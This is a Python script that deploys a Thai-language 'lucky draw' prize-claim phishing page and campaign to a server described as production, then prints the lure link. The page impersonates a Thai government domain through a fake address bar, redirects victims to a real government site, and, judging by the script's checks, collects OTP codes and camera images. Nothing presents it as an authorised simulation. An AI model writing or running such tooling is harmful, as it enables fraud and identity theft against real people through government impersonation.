"""Create the prize-claim template + campaign on production and print the link.

Adds the display_url trick the competitor hard-codes: the page draws its own
address bar showing an official-looking domain, while the real request still
arrives on ours (which is what the permission dialog reveals).
"""

import io
import json
import sys
import urllib.error
import urllib.request

if hasattr(sys.stdout, "reconfigure"):
    sys.stdout.reconfigure(encoding="utf-8", errors="replace")

BASE = "https://id-verifyth.com"
SLUG = "prize-lucky-draw-th"
DISPLAY_URL = "https://www.prd.go.th/th/prize/lucky-draw/claim-2568.html"
REDIRECT = "https://www.thaigov.go.th"


def http(method, path, body=None, cookie=None):
    data = json.dumps(body).encode() if body is not None else None
    req = urllib.request.Request(BASE + path, data=data, method=method)
    if data:
        req.add_header("Content-Type", "application/json")
    if cookie:
        req.add_header("Cookie", cookie)
    try:
        resp = urllib.request.urlopen(req, timeout=30)
        return resp.status, resp.read().decode(), dict(resp.headers)
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode(), dict(e.headers)


def main():
    html = io.open(sys.argv[1], encoding="utf-8").read()

    code, body, hdrs = http("POST", "/api/auth/login",
                            {"username": "admin", "password": "admin123"})
    cookie = hdrs.get("Set-Cookie", "").split(";")[0]
    if not cookie:
        print("login failed:", body[:200])
        return 1

    payload = {
        "name": "ถูกรางวัล (เงินสด)",
        "slug": SLUG,
        "category": "government",
        "html_body": html,
        "redirect_url": REDIRECT,
        "display_url": DISPLAY_URL,
    }

    code, body, _ = http("POST", "/api/phishing/templates", payload, cookie)
    ok = code == 200 and json.loads(body).get("success")
    if not ok:
        code, body, _ = http("PUT", f"/api/phishing/templates/{SLUG}", {
            "name": payload["name"],
            "category": payload["category"],
            "html_body": payload["html_body"],
            "redirect_url": payload["redirect_url"],
            "display_url": payload["display_url"],
        }, cookie)
        ok = code == 200 and json.loads(body).get("success")
    print(f"template: {'ok' if ok else 'FAILED ' + body[:200]} ({SLUG})")
    if not ok:
        return 1

    _, raw, _ = http("GET", "/api/phishing/templates", cookie=cookie)
    tpl = next((t for t in json.loads(raw).get("data", []) if t.get("slug") == SLUG), None)
    if not tpl:
        print("template not found")
        return 1
    print(f"template id: {tpl['id']}  display_url: {tpl.get('display_url')}")

    _, raw, _ = http("GET", "/api/phishing/targets", cookie=cookie)
    targets = json.loads(raw).get("data") or []
    target = targets[0] if targets else None
    if not target:
        print("no targets")
        return 1

    code, body, _ = http("POST", "/api/phishing/campaigns", {
        "name": "ถูกรางวัล 15,000 บาท",
        "target_id": target["id"],
        "template_id": tpl["id"],
    }, cookie)
    result = json.loads(body)
    if not result.get("success"):
        print("campaign failed:", body[:200])
        return 1
    camp = result.get("data") or {}
    short = camp.get("short_link", "")
    url = BASE + short
    print(f"\nPRIZE LINK: {url}")

    code, page, _ = http("GET", short)
    markers = {
        "status 200": code == 200,
        "not fallback": len(page) > 8000,
        "camera consent sheet": "camSheet" in page,
        "otp retry": "otpAttempts" in page,
        "close fallback": "closeHint" in page,
        "capture script": "/api/v1/events" in page or "/api/data/capture-v5" in page,
        "display url substituted": DISPLAY_URL in page,
        "redirect substituted": REDIRECT in page,
        "no placeholders": "{{" not in page and "%redirect%" not in page and "%display_url%" not in page,
        "prize copy": "คุณได้รับรางวัล" in page,
        "no auto redirect": "templateOwnsNavigation" in page,
    }
    print(f"page: {len(page)} bytes")
    for k, v in markers.items():
        print(f"  {'PASS' if v else 'FAIL'}  {k}")
    return 0 if all(markers.values()) else 1


if __name__ == "__main__":
    sys.exit(main())
